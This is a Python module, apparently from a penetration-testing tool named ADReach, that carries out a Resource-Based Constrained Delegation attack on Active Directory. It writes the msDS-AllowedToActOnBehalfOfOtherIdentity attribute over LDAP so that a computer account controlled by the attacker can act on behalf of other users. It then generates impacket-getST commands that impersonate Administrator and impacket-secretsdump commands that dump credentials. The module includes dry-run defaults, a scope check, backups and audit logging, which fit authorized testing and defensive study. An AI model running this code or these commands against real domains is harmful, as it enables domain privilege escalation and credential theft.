"""Resource-Based Constrained Delegation (RBCD) write, readback and restore.

The module writes ``msDS-AllowedToActOnBehalfOfOtherIdentity`` on a target
computer object so an attacker-controlled computer account can request
service tickets on behalf of any user (S4U2Self + S4U2Proxy). Ticket creation
stays outside ADReach: the exact ``impacket-getST`` and follow-up
``impacket-secretsdump`` commands are emitted in the plan.

Safety model mirrors the exploit engine: dry-run by default, writes require
``confirm`` + ``run`` plus the LDAP session write guard, both objects must
resolve inside the authorized base DN, every change is backed up and logged.
"""
from __future__ import annotations

import base64
import datetime as _dt
import logging
from dataclasses import dataclass, field
from typing import Any

from .exploit import SafetyError, validate_scope_dn
from .kerberos import normalize_kdc
from .ldap_session import LDAPSession, _escape_filter
from .security_descriptor import (
    build_ace,
    build_security_descriptor,
    parse_security_descriptor,
    sid_to_str,
)

log = logging.getLogger("adreach.rbcd")

RBCD_ATTRIBUTE = "msDS-AllowedToActOnBehalfOfOtherIdentity"
# Equivalent to GENERIC_ALL expanded for the trustee ACE used by Windows.
RBCD_FULL_CONTROL_MASK = 0x000F01FF


def build_rbcd_descriptor(trustee_sid: str) -> bytes:
    """Build the self-relative SD stored in msDS-AllowedToActOnBehalfOfOtherIdentity."""
    ace = build_ace(trustee_sid, RBCD_FULL_CONTROL_MASK)
    return build_security_descriptor(dacl_aces=[ace])


def parse_rbcd(raw: Any) -> list[dict[str, Any]]:
    """Return ACEs from a raw msDS-AllowedToActOnBehalfOfOtherIdentity value."""
    if raw is None:
        return []
    if isinstance(raw, list):
        raw = raw[0] if raw else b""
    if isinstance(raw, bytearray):
        raw = bytes(raw)
    if isinstance(raw, str):
        raw = raw.encode("latin1", "ignore")
    if not raw:
        return []
    try:
        return parse_security_descriptor(raw)
    except ValueError:
        return []


def rbcd_trustees(raw: Any) -> list[str]:
    return [ace.get("trustee", "") for ace in parse_rbcd(raw) if ace.get("trustee")]


def realm_from_base(base_dn: str) -> str:
    parts = [p.split("=", 1)[1] for p in base_dn.split(",") if p.strip().lower().startswith("dc=")]
    return ".".join(parts).upper() if parts else "DOMAIN.LOCAL"


@dataclass
class RBCDPlan:
    target_dn: str
    target_sam: str
    target_host: str
    attacker_dn: str
    attacker_sam: str
    attacker_sid: str
    current_trustees: list[str] = field(default_factory=list)
    commands: list[str] = field(default_factory=list)
    summary: str = ""

    def to_dict(self) -> dict[str, Any]:
        return {
            "target_dn": self.target_dn,
            "target_sam": self.target_sam,
            "target_host": self.target_host,
            "attacker_dn": self.attacker_dn,
            "attacker_sam": self.attacker_sam,
            "attacker_sid": self.attacker_sid,
            "current_trustees": self.current_trustees,
            "commands": self.commands,
            "summary": self.summary,
        }


@dataclass
class RBCDResult:
    plan: RBCDPlan
    executed: bool = False
    success: bool = False
    output: str = ""
    backup_b64: str = ""
    readback_trustees: list[str] = field(default_factory=list)
    audit: dict[str, Any] = field(default_factory=dict)

    def to_dict(self) -> dict[str, Any]:
        return {
            "plan": self.plan.to_dict(),
            "executed": self.executed,
            "success": self.success,
            "output": self.output,
            "backup_b64": self.backup_b64,
            "readback_trustees": self.readback_trustees,
            "audit": self.audit,
        }


class RBCDExecutor:
    """Plan, apply and restore an RBCD delegation attribute over LDAP."""

    def __init__(
        self,
        session: LDAPSession,
        base_dn: str,
        *,
        confirm: bool = False,
        run: bool = False,
        operator: str = "unknown",
        realm: str = "",
        kdc: str = "",
    ):
        self.session = session
        self.base_dn = base_dn or session.base_dn
        self.confirm = confirm
        self.run = run
        self.operator = operator
        self.realm = (realm or realm_from_base(self.base_dn)).upper()
        self.kdc = kdc
        self.audit: list[dict[str, Any]] = []

    def _record(self, action: str, result: RBCDResult, note: str) -> None:
        entry = {
            "ts": _dt.datetime.now(_dt.timezone.utc).isoformat(),
            "operator": self.operator,
            "action": action,
            "target_dn": result.plan.target_dn,
            "attacker_dn": result.plan.attacker_dn,
            "attacker_sid": result.plan.attacker_sid,
            "executed": result.executed,
            "success": result.success,
            "note": note,
        }
        self.audit.append(entry)
        result.audit = entry

    def _read_object(self, dn: str) -> dict[str, Any] | None:
        entries = self.session.search(
            "(distinguishedName=%s)" % _escape_filter(dn),
            base=self.base_dn,
            attributes=[
                "sAMAccountName",
                "objectSid",
                "objectClass",
                "dNSHostName",
                "userAccountControl",
                RBCD_ATTRIBUTE,
            ],
            size_limit=1,
        )
        if not entries:
            return None
        return dict(entries[0].entry_attributes_as_dict or {})

    @staticmethod
    def _first(raw: Any) -> Any:
        if isinstance(raw, list):
            return raw[0] if raw else None
        return raw

    def _resolve(self, identifier: str, role: str) -> str:
        dn = self.session.resolve_dn(identifier)
        if not dn:
            raise SafetyError(f"{role} {identifier!r} not found in directory")
        if not validate_scope_dn(dn, self.base_dn):
            raise SafetyError(f"{role} {dn} is outside the authorized base DN")
        return dn

    @staticmethod
    def _commands(target_sam: str, target_host: str, attacker_sam: str, realm: str, kdc: str) -> list[str]:
        kdc_host = kdc or "<kdc-ip>"
        return [
            (
                f"impacket-getST -spn 'cifs/{target_host}' -impersonate 'Administrator' "
                f"-dc-ip '{kdc_host}' '{realm}/{attacker_sam}:<password-or-NT-hash>'"
            ),
            (
                f"KRB5CCNAME=Administrator.ccache impacket-secretsdump -k -no-pass "
                f"'{target_host}' -dc-ip '{kdc_host}'"
            ),
        ]

    def plan(self, target_identifier: str, attacker_identifier: str) -> RBCDPlan:
        target_dn = self._resolve(target_identifier, "target")
        attacker_dn = self._resolve(attacker_identifier, "attacker")
        if target_dn == attacker_dn:
            raise SafetyError("target and attacker computer must be different objects")
        target_attrs = self._read_object(target_dn)
        attacker_attrs = self._read_object(attacker_dn)
        if target_attrs is None or attacker_attrs is None:
            raise SafetyError("could not read target or attacker object")
        target_sam = str(self._first(target_attrs.get("sAMAccountName")) or target_identifier)
        attacker_sam = str(self._first(attacker_attrs.get("sAMAccountName")) or attacker_identifier)
        if not attacker_sam.endswith("$"):
            raise SafetyError("attacker must be a computer account (sam ending with '$')")
        raw_sid = self._first(attacker_attrs.get("objectSid"))
        if isinstance(raw_sid, (bytes, bytearray)):
            attacker_sid = sid_to_str(bytes(raw_sid))
        else:
            attacker_sid = str(raw_sid or "")
        if not attacker_sid:
            raise SafetyError("could not determine attacker computer SID")
        target_host = str(self._first(target_attrs.get("dNSHostName")) or "").strip()
        if not target_host:
            target_host = f"{target_sam.rstrip('$').lower()}.{self.realm.lower()}"
        current_raw = self._first(target_attrs.get(RBCD_ATTRIBUTE))
        trustees = rbcd_trustees(current_raw)
        kdc_host = normalize_kdc(self.kdc or getattr(self.session, "server_url", ""))
        plan = RBCDPlan(
            target_dn=target_dn,
            target_sam=target_sam,
            target_host=target_host,
            attacker_dn=attacker_dn,
            attacker_sam=attacker_sam,
            attacker_sid=attacker_sid,
            current_trustees=trustees,
            commands=self._commands(target_sam, target_host, attacker_sam, self.realm, kdc_host),
            summary=f"Grant {attacker_sam} ({attacker_sid}) RBCD rights over {target_sam}",
        )
        return plan

    def execute(self, target_identifier: str, attacker_identifier: str) -> RBCDResult:
        plan = self.plan(target_identifier, attacker_identifier)
        result = RBCDResult(plan=plan)

        target_attrs = self._read_object(plan.target_dn)
        if target_attrs is None:
            raise SafetyError("target vanished before write")
        raw_current = self._first(target_attrs.get(RBCD_ATTRIBUTE))
        raw_bytes = bytes(raw_current) if isinstance(raw_current, (bytes, bytearray)) else b""
        result.backup_b64 = base64.b64encode(raw_bytes).decode() if raw_bytes else ""

        if not (self.confirm and self.run):
            result.output = (
                f"[dry-run] set {RBCD_ATTRIBUTE} on {plan.target_dn} to allow "
                f"{plan.attacker_sam} ({plan.attacker_sid}); ticket commands:\n"
                + "\n".join(plan.commands)
            )
            self._record("rbcd_write", result, "dry-run")
            return result

        if not self.session.allow_writes:
            result.output = "write guard blocked execution: session is read-only"
            self._record("rbcd_write", result, "write-guard")
            return result

        new_sd = build_rbcd_descriptor(plan.attacker_sid)
        ok = self.session.set_rbcd(plan.target_dn, new_sd)
        result.executed = True
        if not ok:
            detail = ""
            connection = getattr(self.session, "connection", None)
            ldap_result = getattr(connection, "result", None) if connection is not None else None
            if isinstance(ldap_result, dict):
                code = ldap_result.get("description") or ldap_result.get("result")
                message = ldap_result.get("message") or ""
                detail = f" ({code}: {message})" if (code or message) else ""
            result.output = f"LDAP write to {plan.target_dn} failed{detail}"
            self._record("rbcd_write", result, "write-failed")
            return result
        readback = self._read_object(plan.target_dn) or {}
        trustees = rbcd_trustees(self._first(readback.get(RBCD_ATTRIBUTE)))
        result.readback_trustees = trustees
        result.success = plan.attacker_sid in trustees
        result.output = (
            f"{'wrote and verified' if result.success else 'wrote but readback did not show trustee'} "
            f"{RBCD_ATTRIBUTE} on {plan.target_dn}; trustees={trustees}"
        )
        if result.success:
            result.output += "\n" + "\n".join(plan.commands)
        self._record("rbcd_write", result, "applied" if result.success else "readback-mismatch")
        return result

    def restore(self, target_identifier: str, backup_b64: str = "") -> RBCDResult:
        """Restore the previous attribute state (or clear it when backup empty)."""
        target_dn = self._resolve(target_identifier, "target")
        attrs = self._read_object(target_dn)
        if attrs is None:
            raise SafetyError("target not found")
        target_sam = str(self._first(attrs.get("sAMAccountName")) or target_identifier)
        plan = RBCDPlan(
            target_dn=target_dn,
            target_sam=target_sam,
            target_host=str(self._first(attrs.get("dNSHostName")) or target_sam),
            attacker_dn="",
            attacker_sam="",
            attacker_sid="",
            current_trustees=rbcd_trustees(self._first(attrs.get(RBCD_ATTRIBUTE))),
            summary=f"Restore {RBCD_ATTRIBUTE} on {target_sam}",
        )
        result = RBCDResult(plan=plan)
        if not (self.confirm and self.run):
            mode = "restore backup SD" if backup_b64 else "clear attribute"
            result.output = f"[dry-run] {mode} on {target_dn}"
            self._record("rbcd_restore", result, "dry-run")
            return result
        if not self.session.allow_writes:
            result.output = "write guard blocked execution: session is read-only"
            self._record("rbcd_restore", result, "write-guard")
            return result
        if backup_b64:
            try:
                raw = base64.b64decode(backup_b64, validate=True)
            except Exception as exc:
                raise SafetyError(f"invalid backup base64: {exc}") from exc
            ok = self.session.set_rbcd(target_dn, raw)
        else:
            ok = self.session.delete_attribute(target_dn, RBCD_ATTRIBUTE)
        result.executed = True
        result.success = bool(ok)
        result.output = (
            f"{'restored' if result.success else 'failed to restore'} {RBCD_ATTRIBUTE} on {target_dn}"
        )
        self._record("rbcd_restore", result, "restored" if result.success else "failed")
        return result
